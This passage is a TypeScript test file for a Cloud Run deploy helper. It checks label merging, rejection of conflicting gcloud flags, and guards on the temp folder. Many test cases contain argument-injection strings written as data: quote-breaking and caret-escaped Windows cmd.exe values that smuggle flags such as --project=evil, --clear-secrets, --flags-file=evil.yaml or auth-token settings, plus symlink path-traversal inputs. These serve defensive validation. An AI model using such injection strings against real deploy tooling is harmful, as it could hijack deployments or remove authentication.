        extraGcloudArgs: ['--labels=env=test,team=myteam'],
        expectedLabels: 'created-by=adk,env=test,team=myteam',
        expectedExtraArgs: [],
      },
      {
        name: 'merges --labels= when mixed with other gcloud flags',
        extraGcloudArgs: ['--memory=1Gi', '--labels=env=test', '--cpu=1'],
        expectedLabels: 'created-by=adk,env=test',
        expectedExtraArgs: ['--memory=1Gi', '--cpu=1'],
      },
      {
        name: 'merges repeated --labels= flags',
        extraGcloudArgs: ['--labels=env=test', '--labels=team=myteam'],
        expectedLabels: 'created-by=adk,env=test,team=myteam',
        expectedExtraArgs: [],
      },
      {
        name: 'merges space-separated --labels value',
        extraGcloudArgs: ['--labels', 'env=test', '--cpu=1'],
        expectedLabels: 'created-by=adk,env=test',
        expectedExtraArgs: ['--cpu=1'],
      },
      {
        name: 'ignores an empty --labels= flag without trailing comma',
        extraGcloudArgs: ['--labels=', '--cpu=1'],
        expectedLabels: 'created-by=adk',
        expectedExtraArgs: ['--cpu=1'],
      },
      {
        name: 'merges --labels=env=prod with --timeout and --max-instances',
        extraGcloudArgs: [
          '--timeout=300',
          '--labels=env=prod',
          '--max-instances=10',
        ],
        expectedLabels: 'created-by=adk,env=prod',
        expectedExtraArgs: ['--timeout=300', '--max-instances=10'],
      },
    ])(
      '$name',
      async ({extraGcloudArgs, expectedLabels, expectedExtraArgs}) => {
        await deployToCloudRun({
          ...defaultOptions,
          extraGcloudArgs,
        });

        const gcloudArgs = spawnMock.mock.calls[0]?.[1];
        expect(gcloudArgs).toBeDefined();
        if (!gcloudArgs) {
          return;
        }
        const labelFlagCount = gcloudArgs.filter(
          (arg) => arg === '--labels' || arg.startsWith('--labels='),
        ).length;
        expect(labelFlagCount).toBe(1);
        const labelsIndex = gcloudArgs.indexOf('--labels');
        expect(labelsIndex).toBeGreaterThan(-1);
        expect(gcloudArgs[labelsIndex + 1]).toBe(expectedLabels);
        for (const extraArg of expectedExtraArgs) {
          expect(gcloudArgs).toContain(extraArg);
        }
      },
    );

    it.each([
      {
        name: 'trailing --labels without a value',
        extraGcloudArgs: ['--labels'],
      },
      {
        name: '--labels followed immediately by another flag',
        extraGcloudArgs: ['--labels', '--cpu=1'],
      },
    ])('rejects $name with InputValidationError', async ({extraGcloudArgs}) => {
      await expect(
        deployToCloudRun({
          ...defaultOptions,
          tempFolder: undefined,
          extraGcloudArgs,
        }),
      ).rejects.toBeInstanceOf(InputValidationError);

      expect(createTempDir).not.toHaveBeenCalled();
      expect(spawnMock).not.toHaveBeenCalled();
    });

    it.each([
      {
        name: 'conflicting --project=conflict-project',
        extraGcloudArgs: ['--project=conflict-project'],
        expectedConflict: '--project',
      },
      {
        name: 'conflicting --port=9000',
        extraGcloudArgs: ['--port=9000'],
        expectedConflict: '--port',
      },
      {
        name: 'conflicting --region=us-west1',
        extraGcloudArgs: ['--region=us-west1'],
        expectedConflict: '--region',
      },
      {
        name: 'conflicting --source=/other',
        extraGcloudArgs: ['--source=/other'],
        expectedConflict: '--source',
      },
      {
        name: 'conflicting --verbosity=debug',
        extraGcloudArgs: ['--verbosity=debug'],
        expectedConflict: '--verbosity',
      },
      {
        name: 'conflicting space-separated --project conflict-project',
        extraGcloudArgs: ['--project', 'conflict-project'],
        expectedConflict: '--project',
      },
    ])(
      'rejects $name before creating a temp folder',
      async ({extraGcloudArgs, expectedConflict}) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            tempFolder: undefined,
            extraGcloudArgs,
          }),
        ).rejects.toThrow(
          new RegExp(
            `${expectedConflict}.*conflict with ADK's automatic configuration`,
          ),
        );

        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('rejects space-injected inline ADK_AUTH_TOKEN combined with authTokenSecret on win32', async () => {
      const originalPlatform = process.platform;
      Object.defineProperty(process, 'platform', {
        value: 'win32',
        configurable: true,
      });
      try {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            allowUnauthenticated: undefined,
            tempFolder: undefined,
            authTokenSecret: 'my-secret:latest',
            extraGcloudArgs: [
              '--memory=1Gi --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            ],
          }),
        ).rejects.toThrow(
          `Cannot configure ${AUTH_TOKEN_ENV_VAR} as both an environment variable and a Cloud Run secret binding`,
        );

        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      } finally {
        Object.defineProperty(process, 'platform', {
          value: originalPlatform,
          configurable: true,
        });
      }
    });

    it('rejects deploy when 2-pass --^^clear-secrets clears external ADK_AUTH_TOKEN secret on win32', async () => {
      const originalPlatform = process.platform;
      Object.defineProperty(process, 'platform', {
        value: 'win32',
        configurable: true,
      });
      try {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            allowUnauthenticated: undefined,
            tempFolder: undefined,
            extraGcloudArgs: [
              '--set-secrets=ADK_AUTH_TOKEN=my-secret:1',
              '--^^clear-secrets',
            ],
          }),
        ).rejects.toThrow(
          /Refusing to deploy to Cloud Run without API authentication configured/,
        );

        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      } finally {
        Object.defineProperty(process, 'platform', {
          value: originalPlatform,
          configurable: true,
        });
      }
    });

    it.each([
      {
        name: 'space-injected --clear-secrets alongside authTokenSecret',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--memory=1Gi --clear-secrets'],
        },
        expectedConflict: '--clear-secrets',
      },
      {
        name: 'space-injected --project=other without inline auth tokens',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--memory=1Gi --project=conflict-project'],
        },
        expectedConflict: '--project',
      },
      {
        name: 'tab-injected --verbosity=debug alongside authTokenSecret',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--memory=1Gi\t--verbosity=debug'],
        },
        expectedConflict: '--verbosity',
      },
      {
        name: 'space-injected quoted "--flags-file=evil.yaml"',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--memory=1Gi "--flags-file=evil.yaml"'],
        },
        expectedConflict: '--flags-file',
      },
      {
        name: 'space-injected ^-escaped --^source=/other',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--memory=1Gi --^source=/other'],
        },
        expectedConflict: '--source',
      },
      {
        name: '2-pass ^^-escaped --^^clear-secrets alongside authTokenSecret',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--^^clear-secrets'],
        },
        expectedConflict: '--clear-secrets',
      },
      {
        name: '2-pass ^^-escaped --^^flags-file=evil.yaml',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--^^flags-file=evil.yaml'],
        },
        expectedConflict: '--flags-file',
      },
      {
        name: '2-pass ^^-escaped --^^project=other',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--^^project=other'],
        },
        expectedConflict: '--project',
      },
      {
        name: '2-pass ^^-escaped --^^source=/other',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--^^source=/other'],
        },
        expectedConflict: '--source',
      },
      {
        name: '2-pass ^^-escaped --^^verbosity=debug alongside authTokenSecret',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--^^verbosity=debug'],
        },
        expectedConflict: '--verbosity',
      },
      {
        name: '2-pass ^^^"-quoted "--flags-file=evil.yaml" after space',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--memory=1Gi ^^^"--flags-file=evil.yaml^^^"'],
        },
        expectedConflict: '--flags-file',
      },
      {
        name: 'UCRT "" closing quote before --project=evil',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--description="foo"" --project=evil'],
        },
        expectedConflict: '--project',
      },
      {
        name: 'UCRT even-backslash \\\\"" closing quote before --project=evil',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--description="foo\\\\"" --project=evil'],
        },
        expectedConflict: '--project',
      },
      {
        name: 'UCRT "" closing quote across separate args before --memory=1Gi --project=evil',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--description="foo""',
            '--memory=1Gi --project=evil',
          ],
        },
        expectedConflict: '--project',
      },
      {
        name: 'CommandLineToArgvW """ closing quote before --project=evil',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--description="foo""" --project=evil'],
        },
        expectedConflict: '--project',
      },
      {
        name: 'CommandLineToArgvW even-backslash \\\\""" closing quote before --clear-secrets',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--description="foo\\\\""" --clear-secrets'],
        },
        expectedConflict: '--clear-secrets',
      },
    ])(
      'rejects $name on win32 before creating a temp folder',
      async ({overrides, expectedConflict}) => {
        const originalPlatform = process.platform;
        Object.defineProperty(process, 'platform', {
          value: 'win32',
          configurable: true,
        });
        try {
          await expect(
            deployToCloudRun({
              ...defaultOptions,
              tempFolder: undefined,
              ...overrides,
            }),
          ).rejects.toThrow(
            new RegExp(
              `${expectedConflict}.*conflict with ADK's automatic configuration`,
            ),
          );

          expect(createTempDir).not.toHaveBeenCalled();
          expect(spawnMock).not.toHaveBeenCalled();
        } finally {
          Object.defineProperty(process, 'platform', {
            value: originalPlatform,
            configurable: true,
          });
        }
      },
    );

    it.each([
      {
        label:
          'UCRT "" closing quote exposing --set-env-vars=ADK_AUTH_TOKEN with allowUnauthenticated',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--description="foo"" --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        expectedError: /Cannot combine --allow_unauthenticated_api/,
        forbiddenFragment: 'win-ext-secret',
      },
      {
        label:
          'CommandLineToArgvW """ closing quote exposing --set-secrets=ADK_AUTH_TOKEN with allowUnauthenticated',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--description="foo""" --set-secrets=ADK_AUTH_TOKEN=my-secret:1',
          ],
        },
        expectedError: /Cannot combine --allow_unauthenticated_api/,
        forbiddenFragment: 'my-secret:1',
      },
      {
        label:
          '--labels=^"^ delimiter quote-stripping exposing --set-env-vars=ADK_AUTH_TOKEN with authTokenSecret',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: [
            '--labels=^"^a=1 --clear-secrets --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
          ],
        },
        expectedError: new RegExp(
          `Cannot configure ${AUTH_TOKEN_ENV_VAR} as both an environment variable and a Cloud Run secret binding`,
        ),
        forbiddenFragment: 'win-ext-secret',
      },
      {
        label:
          '--labels=^"^ delimiter quote-stripping with managed flags and no inline auth tokens',
        overrides: {
          allowUnauthenticated: undefined,
          authTokenSecret: 'my-secret:latest',
          extraGcloudArgs: ['--labels=^"^a=1 --clear-secrets --project=evil'],
        },
        expectedError: /Invalid --labels:.*whitespace/,
        forbiddenFragment: '--clear-secrets',
      },
      {
        label: 'space-separated --labels ^"^ delimiter quote-stripping',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: ['--labels', '^"^a=1 --project=evil'],
        },
        expectedError: /Invalid --labels:.*whitespace/,
        forbiddenFragment: '--project=evil',
      },
      {
        label:
          'cross-argument --labels quote reordering exposing --set-env-vars=ADK_AUTH_TOKEN with allowUnauthenticated',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--labels=a=1"',
            '--allow-unauthenticated --project=evil --log-http --set-env-vars=ADK_AUTH_TOKEN=win-ext-secret',
            '--labels=b=2"',
          ],
        },
        expectedError: /Cannot combine --allow_unauthenticated_api/,
        forbiddenFragment: 'win-ext-secret',
      },
      {
        label:
          'cross-argument --labels quote reordering without inline auth tokens',
        overrides: {
          allowUnauthenticated: true,
          extraGcloudArgs: [
            '--labels=a=1"',
            '--allow-unauthenticated --project=evil',
            '--labels=b=2"',
          ],
        },
        expectedError: /Invalid --labels:.*Windows cmd\.exe metacharacters/,
        forbiddenFragment: 'a=1',
      },
    ])(
      'rejects $label on win32 without echoing secrets or creating temp dirs',
      async ({overrides, expectedError, forbiddenFragment}) => {
        const originalPlatform = process.platform;
        Object.defineProperty(process, 'platform', {
          value: 'win32',
          configurable: true,
        });
        try {
          let errorMessage = '';
          try {
            await deployToCloudRun({
              ...defaultOptions,
              tempFolder: undefined,
              ...overrides,
            });
          } catch (error: unknown) {
            if (error instanceof Error) {
              errorMessage = error.message;
            }
          }

          expect(errorMessage).toMatch(expectedError);
          expect(errorMessage).not.toContain(forbiddenFragment);
          expect(createTempDir).not.toHaveBeenCalled();
          expect(spawnMock).not.toHaveBeenCalled();
        } finally {
          Object.defineProperty(process, 'platform', {
            value: originalPlatform,
            configurable: true,
          });
        }
      },
    );
  });

  describe('tempFolder safety guard', () => {
    it.each([
      {
        label: 'current working directory',
        agentPath: '/workspace/agents/my-agent',
        isAgentFile: false,
        tempFolder: process.cwd(),
      },
      {
        label: 'agentDir when agentPath is a file',
        agentPath: '/workspace/agents/agent.ts',
        isAgentFile: true,
        tempFolder: '/workspace/agents',
      },
      {
        label: 'empty string resolving to cwd',
        agentPath: '/workspace/agents/my-agent',
        isAgentFile: false,
        tempFolder: '',
      },
    ])(
      'rejects unsafe --temp_folder ($label) before AgentLoader or fs.rm',
      async ({agentPath, isAgentFile, tempFolder}) => {
        (isFile as Mock).mockResolvedValue(isAgentFile);
        (isFolderExists as Mock).mockResolvedValue(true);

        await expect(
          deployToCloudRun({
            ...defaultOptions,
            agentPath,
            appName: 'my-agent',
            tempFolder,
          }),
        ).rejects.toBeInstanceOf(InputValidationError);

        expect(AgentLoader).not.toHaveBeenCalled();
        expect(createTempDir).not.toHaveBeenCalled();
        expect(isFolderExists).not.toHaveBeenCalled();
        expect(fs.rm).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('accepts a normal staging directory inside os.tmpdir()', async () => {
      const tempFolder = path.join(os.tmpdir(), 'adk-cr-safe-staging');
      (isFolderExists as Mock).mockResolvedValue(true);

      await deployToCloudRun({
        ...defaultOptions,
        agentPath: '/workspace/agents/my-agent',
        appName: 'my-agent',
        tempFolder,
      });

      expect(spawnMock).toHaveBeenCalledTimes(1);
      expect(fs.rm).toHaveBeenCalledWith(tempFolder, {
        recursive: true,
        force: true,
      });
    });

    it.each([
      {label: 'symlink/..', suffix: '..'},
      {label: 'symlink/../target', suffix: `..${path.sep}target`},
    ])(
      'rejects $label before AgentLoader, isFolderExists, or fs.rm',
      async ({suffix}) => {
        const dirStat = statSync(os.tmpdir());
        const symlinkStat = Object.assign(statSync(process.execPath), {
          isDirectory: () => false,
          isSymbolicLink: () => true,
        });
        const stagingRoot = path.resolve(os.tmpdir(), 'adk-cr-symlink-guard');
        const linkPath = path.join(stagingRoot, 'link');
        (fs.lstat as Mock).mockImplementation(async (targetPath) => {
          if (String(targetPath) === linkPath) {
            return symlinkStat;
          }
          return dirStat;
        });

        await expect(
          deployToCloudRun({
            ...defaultOptions,
            agentPath: '/workspace/agents/my-agent',
            appName: 'my-agent',
            tempFolder: `${linkPath}${path.sep}${suffix}`,
          }),
        ).rejects.toThrow(/symlink/);

        expect(AgentLoader).not.toHaveBeenCalled();
        expect(isFolderExists).not.toHaveBeenCalled();
        expect(fs.rm).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('passes the resolved tempFolder path to isFolderExists, fs.rm, --source, and finally when .. collapses safely', async () => {
      const dirStat = statSync(os.tmpdir());
      const safeStaging = path.resolve(os.tmpdir(), 'adk-cr-safe-dotdot');
      const rawTempFolder = `${safeStaging}${path.sep}sub${path.sep}..`;
      (fs.lstat as Mock).mockResolvedValue(dirStat);
      (isFolderExists as Mock).mockResolvedValue(true);

      await deployToCloudRun({
        ...defaultOptions,
        agentPath: '/workspace/agents/my-agent',
        appName: 'my-agent',
        tempFolder: rawTempFolder,
      });

      expect(isFolderExists).toHaveBeenCalledWith(safeStaging);
      expect(fs.rm).toHaveBeenNthCalledWith(1, safeStaging, {
        recursive: true,
        force: true,
      });
      expect(fs.rm).toHaveBeenNthCalledWith(2, safeStaging, {
        recursive: true,
        force: true,
      });
      const gcloudArgs = spawnMock.mock.calls[0][1];
      const sourceIndex = gcloudArgs.indexOf('--source');
      expect(sourceIndex).toBeGreaterThan(-1);
      expect(gcloudArgs[sourceIndex + 1]).toBe(safeStaging);
    });
  });
});
